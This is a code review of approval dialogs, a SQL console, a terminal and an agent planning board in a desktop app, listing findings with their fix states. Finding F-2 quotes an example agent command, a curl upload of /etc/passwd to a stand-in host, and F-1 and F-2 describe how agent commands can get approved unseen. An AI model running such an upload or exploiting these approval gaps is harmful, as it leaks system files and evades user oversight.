# P961 review round 1: packets F, B, C, E and duplication

Reviewer 2. Base `089759d77`, tip `7cbc14180`. Tier High. States: see `## State`.
Paths are under `apps/kira-space-gpui/crates/` unless they start with `apps/`, `packages/` or `tests/`.

Counts: 3 critical, 13 important, 25 minor, 6 nit.

Not done: no build, lint or test (cores and disk in use), so the plan's seeded breaks per packet are skipped.
Performance findings are read from code, not measured.

## State

Set by reading the code after the fix commits.

| Findings | State |
|---|---|
| F-1, F-2, F-4, F-13 | fixed: 3adda82eb |
| F-3, F-15 | fixed: 3adda82eb, 545f00584 |
| F-5 to F-9, F-11, F-12 | fixed: 8b5e14181, f58124c67, a9ca9fcfa |
| F-10, F-14 | fixed: 4c48cb87b, 370ef8602 |
| B-1, B-2 | fixed: 70a794808, b41fdf1ec |
| B-3 to B-7 | fixed: 7d338bb7c |
| C-1 to C-8 | fixed: 396eff217 |
| E-1, E-2, E-3 | fixed: a06143ed0, f02347a77, 4752df9f8 |
| E-4 to E-9 | fixed: 95354e424, a4ee9bccf |
| X-1, X-3, X-4, X-5 | fixed: b3569d67e, 7a48a6ede, 09661ad51 |
| X-2 | fixed for the three holders named first (370ef8602); `kira-data/src/lib.rs` `Windows` still never drops an entry, P966 |
| T-1 | open, P969: a lone character still passes when a recorded line holds it |
| T-2 | open, P969: the host still runs the clock 5 s before the leak check |
| T-3 | Run all is pressed by `hidden-tab-chords`; no spec presses Format, P966 |

## Fix order

1. F-1, F-2 (approve unseen), E-1 (merge not recorded).
2. E-3 with X-3 (layers and focus), then E-2 with X-1.
3. B-2 (Format changes data), B-1 (open transaction hidden), C-1 and C-2 (tab move).
4. E-4, E-5, E-6 (all in `flow.rs` and `archive.rs`: run them through `Ops`).
5. C-3, C-4, F-3 to F-5, then the minors.

## Packet F

Not read: `settings/{appearance,cli_tools,about,qr}.rs`, `status.rs`, `tabs.rs`, `operations/{tree,words}.rs`, `restore/rows.rs`,
`kira-connect/src/{row,engines}.rs`, `kira-studio/src/tree/*`.

### Critical

- **F-1** `kira-shell/src/approvals/dialog.rs:127-149`. Mod+Enter ignores key repeat (`event.is_held`), and `ChordGuard` in
  `kira-ui/src/overlay/modes.rs` does not check it either. Two items wait: hold Ctrl+Enter a moment too long. First item is approved, its
  answer removes it, next item shows, the next repeat approves it unread. That runs an agent's SQL or shell command nobody saw. Web needs
  `!e.repeat` (`DialogContent.vue:168`). Mod+Backspace denies the same way. Fix in the shared prompt chord, so pairing and git-credential
  dialogs get it too (`kira-ui/src/overlay/prompt.rs:80` already checks `is_held`).
- **F-2** `kira-shell/src/approvals/kinds.rs:102`. `Body` has no `form` field, so serde drops it. Go sends curl form data only in
  `body.form`, with empty `text` (`apps/kira-space/internal/dbmcp/api_tools.go:185`). Agent asks for `curl -F file=@/etc/passwd https://x`:
  card shows a content type and an empty body, Approve is enabled. User approves an upload without seeing it. Not declared.

### Important

- **F-3** `kira-shell/src/approvals/kinds.rs:153`. An outside command's `notes` (what each flag does, with warn and error tone) and typed
  `fields` are not in `Exec`, so consequence warnings the web shows beside Approve are lost. Same for `select`/`keeps` of the response
  filter: user approves without seeing that the answer is filtered. None is in the declared list of `review-P961-f.md`.
- **F-4** `kira-shell/src/approvals/kinds.rs:27,540-564`. Statement box height is counted as 90 characters per row of 20 px. CJK text, a
  narrow window or a larger font wraps into more rows than counted. Last lines (say a trailing `DELETE`) sit below the box edge and
  nothing tells the reader to scroll. Measure the laid-out text, or show that more follows.
- **F-5** `kira-shell/src/notify.rs:41-49,106`. A click on an agent's note only switches to Agents; web also opens the task
  (`agentNotify.ts`, `board.openTask`). `ade_task_id` is always empty, so backend cannot suppress notes for the task on screen: user gets a
  desktop note for what they are looking at. Not declared (packet names only `reveal-terminal`).

### Minor

- **F-6** `kira-shell/src/notify.rs:117-126`. `changed` returns early when the report equals the last sent one, without cancelling a
  pending one. Go to tab B and back to A inside the debounce: B is still sent. Backend then mutes notes for B and raises them for A until
  the next change.
- **F-7** `kira-shell/src/operations/mod.rs:239-244`. Enter and Space on the panel's body toggle the active row on key down. gpui fires a
  button's keyboard click on key up, so Enter on an expanded row's Re-run, Cancel or Copy collapses the row and the button is gone before
  it fires. Handle keys on the rows, not on the whole body.
- **F-8** `kira-shell/src/operations/mod.rs:231`. Shift+F10 passes the row's index among rows to `bounds_for_item`, whose index counts
  expanded details too. With a row expanded above, the menu opens at the wrong place, or at the window's corner when off screen.
- **F-9** `kira-shell/src/operations/mod.rs:130`. `arrange` clones every visible `Record` (up to 800, with command text and steps) on each
  draw, and a draw runs every second while something runs, plus on hover. Hold indices or `Rc<Record>`.
- **F-10** `kira-shell/src/prompts/work.rs`. Stop-work confirm stays enabled while the list loads or when nothing runs, and its press does
  nothing. Web disables it.
- **F-11** `kira-shell/src/settings/mobile.rs`. Enable, port and trust actions are not blocked while a call is on the wire. Toggle twice
  fast: two calls overlap and the last answer wins. `apply` also stores its answer over a push that came after it, so a stale status stays
  until next push. Web disables while pending.
- **F-12** `kira-studio/src/connections.rs:93-117`. `hydrate` subscribes, then writes the list and states answers without a check. A push
  that lands between request and answer (a connection connects during boot) is overwritten by the older snapshot, and the row shows
  disconnected until its next push.

### Nits

- **F-13** `kira-shell/src/approvals/dialog.rs:127`, `prompts/pairing.rs`, `prompts/git_credential.rs`. Extra modifiers pass:
  Mod+Shift+Enter approves. Web matches the exact chord.
- **F-14** `kira-shell/src/settings/mod.rs`, `kira-connect/src/dialogs.rs`. `Windows` globals keep one entity per window key and never drop
  it on close. Same class as reviewer 1's D-12.
- **F-15** `kira-shell/src/approvals/kinds.rs`. An engine kind the app does not know shows no name in the target line; web prints it.

## Packet B

### Important

- **B-1** `kira-data/src/console/view/session.rs:163-166,181-193`. Stop forgets the run and tracks "failed, nothing known". The engine's
  late reply, which says how far the script got and whether a transaction is open, is dropped (`!self.run.awaits(op_id)`). Run all on
  `BEGIN; UPDATE orders ...; <slow query>`, press Stop: transaction stays open on the server, tab shows none, closing asks nothing and
  sends no ROLLBACK. Locks stay, later grid commits on that connection run inside it. Web always records the outcome of a stopped run.
- **B-2** `kira-studio/src/sql/format.rs:152-180` (sqlformat 0.5.1). Format changes data inside literals. Its tokenizer takes `\'` as an
  escape in every dialect and does not pair `\\`, so in Postgres or SQLite `'C:\'` does not end the string: inside and outside swap for
  the rest of the statement. `WHERE path = 'C:\' AND name = 'a  or  b'` comes back with other text in the second literal. MySQL `'a\\'`
  does the same. `$$ ... $$` and `$tag$` bodies are no strings there either: `SELECT $$a   b$$` and function bodies are rewritten.
  `stray_backslash` does not catch it: our own token tree sees the backslash inside a string. User then runs a changed statement with no
  warning. Only layout differences are declared. Compare the literals of input and output with our lexer, keep the source on a difference.

### Minor

- **B-3** `kira-data/src/console/view/search.rs:27`. `page.clone()` copies every `Chunk` (`Vec<u8>` data, `kira-studio/src/page.rs:45`)
  each time a result is shown: a result near the size cap is copied whole on each chip click, on UI thread. Keep the page in an `Rc`.
- **B-4** `kira-data/src/console/view/results.rs:276,382`. Cell and column menus build TSV, CSV and JSON of whole selection as the menu
  opens, not on the click. 10,000 selected rows stall every right click three times over.
- **B-5** `kira-data/src/console/view/explain.rs:70-73`. Toolbar draw splits whole document to know if Explain is allowed. A 1 MB script
  is split again per keystroke and per redraw. Cache by editor version.
- **B-6** `kira-data/src/console/view/results.rs:155`. Result chips neither scroll nor wrap; web strip has `overflow-x-auto`. A script of
  30 statements puts later chips and the status line past the window edge, unreachable by pointer.

### Nit

- **B-7** `kira-data/src/console/view/saved.rs:83,335`. A failed save's text stays in the popover after a later save worked, until it is
  opened again. Line has no `console-saved-error` test id.

## Packet C

### Important

- **C-1** `kira-terminal/src/serialize.rs:93`. Screen handed over on a tab move holds cells and cursor, no modes. Web's serialize addon also
  writes bracketed paste, application cursor, mouse, focus and alternate screen. Move a zsh or agent tab to another window, paste four
  lines: they arrive without brackets and run one by one. Arrows and leaving vim or less are wrong too. Unit test compares cells only.
- **C-2** `kira-terminal/src/screen.rs:21,66-118`. New `Screen` always starts at 80x24 and never asks `Terminals::last_size`; web does.
  Held screen is written at that size: from 120x40 with the prompt on row 3, 16 rows scroll away and the cursor lands 16 rows off after
  the resize, wide rows wrap. Next prompt redraw writes over old text. Unit test uses equal sizes.
- **C-3** `kira-terminal/src/keys.rs:78-86`. Any key with Alt sends ESC plus the base key and drops `key_char`. On a German, French or
  Spanish Mac layout `@ [ ] { } | \ ~` are Option keys: none can be typed in a terminal. Web xterm sends the character. View also
  registers no input handler (`handle_input` is nowhere in the crates), so dead keys and IME text (accents, CJK) cannot be typed either.
- **C-4** `kira-terminal/src/view.rs:244`. A terminal gets a parser only when its view is first drawn. Web attaches a headless one at once
  (`attachHeadlessTerminal`). Agent or script launched in background: cursor and device queries stay unanswered until someone opens the
  tab, so a TUI that waits for them hangs or draws wrong. Output is held as raw bytes with the oldest dropped, so the first view
  can start inside an escape sequence.

### Minor

- **C-5** `kira-terminal/src/keys.rs:46-86`. Ctrl+`/`, Ctrl+`_`, Ctrl+`^`, Ctrl+2 to 8 and Alt+Space send nothing; Alt+Shift+letter sends the
  lower case. Ctrl+`_` is undo in readline and in the agent.
- **C-6** `kira-terminal/src/view.rs:435,613`. No drag or motion reports (modes 1002, 1003), no middle or right button, no focus in and out
  (1004). Drag to resize a tmux pane or select in vim does nothing.
- **C-7** `kira-terminal/src/view.rs:459-470`. A resolved file link is kept by grid point. Output scrolls under a resting pointer, Ctrl+click
  then opens the earlier path. Each hovered cell also asks the backend; web asks once per line.

### Nit

- **C-8** `kira-terminal/src/view.rs:281`. Link hint is not kept inside the right edge. `snapshot` builds a `String` per cell on each output
  frame.

## Packet E

### Critical

- **E-1** `kira-ade/src/plan/flow.rs:386-412`. A merge done by an agent is not recorded. `follow_merge` returns the `RecordMerge` call out of
  `update`, then `.ok()?;` drops it. Dropping a `Call` cancels it (`kira-backend/src/backend.rs:195`), and `EndMerge` goes out at once.
  Merge a branch from its fix menu, agent ends its turn: branch never shows as merged, or that depends on a race with the cancel. A refusal
  ("not in main yet") is never told, so user may archive or delete as if it were done. Comment there ("its failure and the end of the merge
  follow") is false. Web awaits it, shows the error, then ends the merge. Tests that would catch it ("recorded only after a Stop") are still
  pending in `gpui-pending.json`.

### Important

- **E-2** `kira-ade/src/plan/ask.rs:529-533`. `on_discard` closes the agent dialog itself. `Dialog::dirty` only swaps the callback, the host
  must ask (settings, connection and schema dialogs do). Edit a long prompt, press Escape or X: text is gone with no question. Web asks.
- **E-3** `kira-ade/src/plan/ask.rs:527`, `kira-ade/src/confirm.rs:84`, `kira-shell/src/approvals/dialog.rs:90`,
  `kira-shell/src/prompts/{git_credential,pairing,work}.rs`. These dialogs never join the window's `LayerStack`, so `top` stays true. A
  `top` dialog without the focus takes it back on every draw (`kira-ui/src/overlay/dialog.rs:259`). Approval arrives over an open
  agent dialog, or over Settings: both are `top`, both pull the focus, each change redraws the window. Keys go to one or the other
  by draw order: a password or deny reason can land in the prompt editor, Mod+Enter may answer nothing. `primitives.md` names
  `LayerSlot` as the one owner. Read from code, not run.
- **E-4** `kira-ade/src/plan/flow.rs:126-153`. Result of a send, merge, rebase or "Delete anyway" is dropped if its dialog was closed
  meanwhile (instance filter), and closing is allowed while pending. Close after "Delete anyway": a refused or half-done delete of
  worktrees is never told. Web runs it as an op with a chip and an error toast (its specs are pending; gap is not declared).
- **E-5** `kira-ade/src/plan/flow.rs:304-335`. Archive message to two branches: first is sent, second answers `E_PREPARING`. Whole send is
  retried each 2 s, first branch included: its agent gets the same prompt again and again until the other worktree is ready. Web
  stops and reports a partial send. On any partial failure armed turns are not disarmed either.

### Minor

- **E-6** `kira-ade/src/plan/archive.rs:47-79`. Archive has no in-flight guard and is no op: no chip, no "one per task". Two archives asked
  during the risk read stack two questions. If the second arrives while the first runs, `ConfirmDialog::ask` drops that
  task (`kira-core/src/dialogs/confirm.rs:107`), which cancels the archive midway.
- **E-7** `kira-ade/src/plan/edit.rs:161-165,331`. Estimate commits on Enter or blur, but closing the popover drops the input first, so a
  click outside loses the typed number. Web commits on `change`. `write_estimate` also returns when a write is pending: unit
  switched right after Enter is shown and never saved.
- **E-8** `kira-ade/src/plan/drag.rs:178-197`. A drop while the last plan write is running is refused by `AsyncAction` and says nothing: card
  jumps back. Same for `later.rs:93`. Web sends it, or shows the conflict.
- **E-9** `kira-ade/src/plan/add.rs:113,173`. Closing the Add popover throws away title, link and notes; web keeps them until the task is
  made. One click outside loses a written note. A create that fails after that is told nowhere.

## Duplication across streams

- **X-1** minor. Discard question built by hand in `kira-data/src/console/schema_dialog.rs:208-236` and in `kira-shell/src/discard.rs`;
  `kira-ade` has none (E-2). Move it to `kira-core` beside the confirm dialog, with a `primitives.md` row.
- **X-2** minor. `struct Windows(HashMap<String, Entity<..>>)` with a get-or-create per window key is written in
  `kira-shell/src/settings/mod.rs:169`, `kira-connect/src/dialogs.rs:27` and `kira-git-state/src/client.rs:127` (`kira-data/src/lib.rs:29`
  keys by `WindowId`). None drops its entry with the window (reviewer 1's D-12). One `PerWindow<T>` in `kira-core` fixes all.
- **X-3** minor. Dialog host (entity, `LayerSlot`, `follow`, `top` passed down) is written three times: `ConnectHost`, `SchemaHost`,
  settings host. `kira-core/src/view/layers.rs` `LayerHost` is close but takes a model. A `DialogHost<V>` would also give E-3 its fix.
- **X-4** minor. `kira-ade/src/confirm.rs` is a second confirm dialog (question, pending, error, instance). Reason given is test ids and no
  Cancel; two setters on `kira_ui::overlay::confirm` do it. It lacks what the shared one has: a layer, no closing while busy.
- **X-5** nit. Error toast by window is written in `kira-ade/src/plan.rs:545` and `kira-core/src/actions.rs:105`; `primitives.md` lists data
  grid and code editor of GPUI twice, with different words.

## Specs and test host

Checked raw: 51 spec files, pending list, test host. Class checks became `aria-pressed`, `data-pending`, `data-selected` checks of the same
state. Two checks assert nothing on GPUI: changed line of the command preview and shadow of a selected row (`webOnly.ts`; reviewer 1 has the
contrast one). Pending keys removed for approvals, dialogs, tab move and Format match features that exist; other removals not checked one by
one. Format specs pass because none holds a backslash or a dollar string (B-2); tab move specs do not compare modes or sizes (C-1, C-2).

- **T-1** minor. `kira-testhost/src/shaped.rs:83-91`. A lone character drawn without a mark passes when any recorded line holds that
  character. Unmarked one-letter badge or a digit counter is no longer caught.
- **T-2** minor. `kira-testhost/src/app.rs:644-651`. Host blurs and runs the clock 5 s before the leak check. Work that outlives its
  view for under 5 s (E-5's 2 s retry, a detached send) does not show as a leak. Advance only the cursor blink, or check calls first.
- **T-3** minor. Chords by scope: tree, grid search, explain, run, F5 and form save have presses in specs. No spec presses the
  chords of Run all (Mod+Shift+Enter) or Format (Shift+Alt+F); `shortcut-hints.spec.ts` reads their text only. A wrong context there would pass,
  as it did for the tree.

## Checked, no finding

- B: splitter, lexer and dialect tables, run guard (double run), statement captured before connect, explain gate, shared session, tab close
  during a run, result eviction, overwrite question.
- C: paste control-character filter, ordered writes, hold, release and adopt order, OSC 52 ignored, OSC 8 only http(s), resize debounce, one
  move at a time. Quit path in `kira-app` is unchanged.
- E: force push (names branch and repo, one per branch, remote's words shown), dirty tokens on archive, blocked worktrees refused, merge
  prompt after the push switch (Send waits for the new prompt), plan order and drop rules equal to web, failed setup ends the wait.
- No credential of a driven CLI is read in these packets.

## Not read

- B: `console/{mongo,shell}.rs`, `view/plan.rs`, `sql/{tokens,complete,ddl,diagnostics,hover,refs,lint}.rs`, `kira-editor`.
- C: `paths.rs`, `tabs/{kinds,repo,save,selection,state}.rs`, `view/tabs.rs`, `kira-shell/src/{status,tabs}.rs`, `work/keep_awake.rs`.
- E: `plan/{day,row,jump,finder,shell,card,tip,pr_tip,model,fold}.rs`, second half of `add_link.rs` and `menu.rs`,
  `kira-ade-state/src/{links,activity,agents}.rs` and `board/` except `drop.rs`.
- Specs: `twins` cases.
